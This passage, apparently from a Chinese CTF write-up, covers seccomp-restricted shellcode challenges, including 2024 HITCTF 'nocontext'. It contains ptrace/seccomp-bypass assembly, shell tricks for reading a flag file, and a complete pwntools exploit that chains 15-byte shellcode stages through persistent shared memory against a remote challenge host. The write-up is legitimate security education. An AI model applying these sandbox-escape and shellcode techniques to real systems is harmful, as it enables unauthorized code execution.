    mov rsi,rbx
    mov rdi, {PTRACE_CONT}  /* PTRACE_CONT */
    push {NR_ptrace}
    pop rax
    syscall
    js error

/* Wait seccomp  */
    xor rdi, rdi
    push {NR_wait}
    pop rax
    syscall

    xor r10,r10
    xor rdx,rdx
    mov rsi,rbx
    mov rdi,{PTRACE_DETACH}
    push {NR_ptrace}
    pop rax
    syscall
    hlt
"""
```

顺便学了个在有shell的情况下不触发open调用拿flag的方法

```sh
echo * #等效ls

while IFS = read -r line; do
    echo "$line"
done < flag
#等效cat flag
```

```sh
while IFS= read -r -n1 char; do
  echo "Character: $char"
done < file.txt

while IFS= read -r line; do
  echo "Line: $line"
done < file.txt
```

sh后接文件名会作为shell执行,无论是否有执行权限

例如`sh flag`也能读取flag,但会触发open

# 2024hitctf-nocontext

程序并不复杂

```c
__int64 __fastcall main(int a1, char **a2, char **a3)
{
  char *dest; // [rsp+8h] [rbp-8h]

  setbuf((FILE *)&dword_0, 0LL);
  setbuf((FILE *)&dword_0, 0LL);
  setbuf((FILE *)&dword_0, 0LL);
  dest = (char *)mmap((void *)0x19260817000LL, 0x1000uLL, 7, 50, -1, 0LL);
  if ( dest == (char *)-1LL )
  {
    perror("mmap");
    exit(-1);
  }
  printf("shellcode: ");
  memcpy(dest, &unk_4020, 0xAEuLL);
  read(0, dest + 174, 0xFuLL);
  mprotect(dest, 0x1000uLL, 5);
  sub_12EF();//沙盒
  ((void (*)(void))dest)();
  return 0LL;
}
```

有几个严苛的条件

1. 只能读取15个字节作为shellcode
2. 沙盒严格限制
3. shellcode执行前覆盖所有的寄存器

官方给出的解是利用shm(共享内存,kernelpwn中应该遇见过),shm有一个特点就是**其持久存在**,创建的共享内存只要不主动取消或者关机就会一直存在

利用这一点可以多次运行程序每次完成一个任务最终完成利用

1. 申请一段可写可执行的共享内存,由于远程环境是干净的docker,于是返回的shmid一定是0
2. 将第一步申请的内存附加到进程,并写入shellcode
3. 将第一步申请的内存附加到进程,跳转到shellcode执行

整个过程被分解为这三个部分,剩下的就是shellcode的构造,这部分也并不简单

首当其冲的就是控制参数寄存器,但15个字节显然还是捉襟见肘,所以可以利用程序自带的那部分通过rax复制的代码,首先清零rax,跳转到前方清空其他寄存器

```
shl eax, 28
jo $-0x30
```

由于操作eax寄存器会自动置零rax高32位,同时由于左移操作存在溢出,所以下面的jo会跳转执行

清零能够为接下来的工作缩短一些字节

1. ```asm
   mov al, 0x1d / *shmget* /
   inc esi
   mov dx, 0777
   syscall

   ````
      对于shmget第一个参数key可以让其为0不理会,第二个参数会自动页对齐,第三个参数权限管理则需要更多的字节

   2. ```asm
      mov dh, 0x80
      mov al, 0x1e /* shmat */
      syscall
      xchg rsi, rax
      syscall
   ````

   由于上一步的shmget一定返回0,所以shmat的第一个参数可以不理会,第二个参数也可以为零让系统自动选择,第三个参数是为接下来的read做准备以及设置必要的flag标志位

   shmat之后,交换rsi与rax,因为此时rax是共享内存地址,rsi是0,交换之后正好是从标准输入读取到共享内存
2. ```asm
   mov dh, 0x80
   mov al, 0x1e / *shmat* /
   syscall
   jmp rax

   ````
      此时再次附加之前的内存,并跳转到执行

   最终exp(来自出题人)

   ```py
   from pwn import *
   import time
   import sys

   context.binary = "./sc3"
   context.terminal = ["tmux", "splitw", "-h"]

   IN_DEBUG = False
   gdb_args = """
   """

   def interrupt(io):
       global IN_DEBUG
       if IN_DEBUG:
           gdb.attach(io, gdb_args)

   def tob(a):
       if isinstance(a, str):
           return bytes(a, encoding="latin1")
       elif isinstance(a, bytes) or isinstance(a, bytearray):
           return a
       else:
           return bytes(str(a), encoding="latin1")

   def gen_io() -> tube:
       global IN_DEBUG
       if len(sys.argv) <= 1 or sys.argv[1] == "l":
           return process(context.binary.path)
       elif sys.argv[1] == "m":
           IN_DEBUG = True
           return process(context.binary.path)
       elif sys.argv[1] == "r":
           return remote("2ee301ba5b1b.target.yijinglab.com", 52027)

       raise Exception(f"Unknown option {sys.argv[1]}")

   pre_sc = asm(
       """
       mov eax, 7
       mov ecx, 0
       cpuid
       shr ebx, 16
       and ebx, 1
       jz clear_mm
       clear_zmm:
           vpxorq zmm16, zmm16, zmm16
           vpxorq zmm17, zmm17, zmm17
           vpxorq zmm18, zmm18, zmm18
           vpxorq zmm19, zmm19, zmm19
           vpxorq zmm20, zmm20, zmm20
           vpxorq zmm21, zmm21, zmm21
           vpxorq zmm22, zmm22, zmm22
           vpxorq zmm23, zmm23, zmm23
           vpxorq zmm24, zmm24, zmm24
           vpxorq zmm25, zmm25, zmm25
           vpxorq zmm26, zmm26, zmm26
           vpxorq zmm27, zmm27, zmm27
           vpxorq zmm28, zmm28, zmm28
           vpxorq zmm29, zmm29, zmm29
           vpxorq zmm30, zmm30, zmm30
           vpxorq zmm31, zmm31, zmm31
       clear_mm:
           vzeroall
           mov rax, 0x123456789abcdef0
           mov rbx, rax
           mov rcx, rax
           mov rdx, rax
           mov rdi, rax
           mov rsi, rax
           mov rbp, rax
           mov rsp, rax
           mov r8, rax
           mov r9, rax
           mov r10, rax
           mov r11, rax
           mov r12, rax
           mov r13, rax
           mov r14, rax
           mov r15, rax
       """
   )

   print("".join(["\\x" + hex(v)[2:].rjust(2, '0') for v in pre_sc]))

   sc3_pre = asm(
       """
       shl eax, 28
       jo $-0x30
       mov al, 0x1d /* shmget */
       inc esi
       mov dx, 0777
       syscall
       """
   )

   sc3 = asm(
       """
       shl eax, 28
       jo $-0x30
       mov dh, 0x80
       mov al, 0x1e /* shmat */
       syscall
       xchg rsi, rax
       syscall
       """
   )

   sc3_post = asm(
       """
       shl eax, 28
       jo $-0x30
       mov dh, 0x80
       mov al, 0x1e /* shmat */
       syscall
       jmp rax
       """
   )

   main_sc = asm(
       f"""
       lea rsp, [rip + 0x800]
       mov r8, rsp
       add r8, 0x200
       {shellcraft.open("/flag", 0)}
       {shellcraft.read("rax", "r8", 0x100)}
       {shellcraft.write(1, "r8", 0x100)}
       """
   )

   print(len(sc3_pre))
   print(len(sc3))
   print(len(sc3_post))

   io = gen_io()
   interrupt(io)

   # pause()
   io.sendafter(b"shellcode: ", sc3_pre)
   io.interactive()

   io = gen_io()
   interrupt(io)
   io.sendafter(b"shellcode: ", sc3)
   pause()
   io.send(main_sc)
   io.interactive()

   io = gen_io()
   interrupt(io)
   io.sendafter(b"shellcode: ", sc3_post)
   io.interactive()
   ````
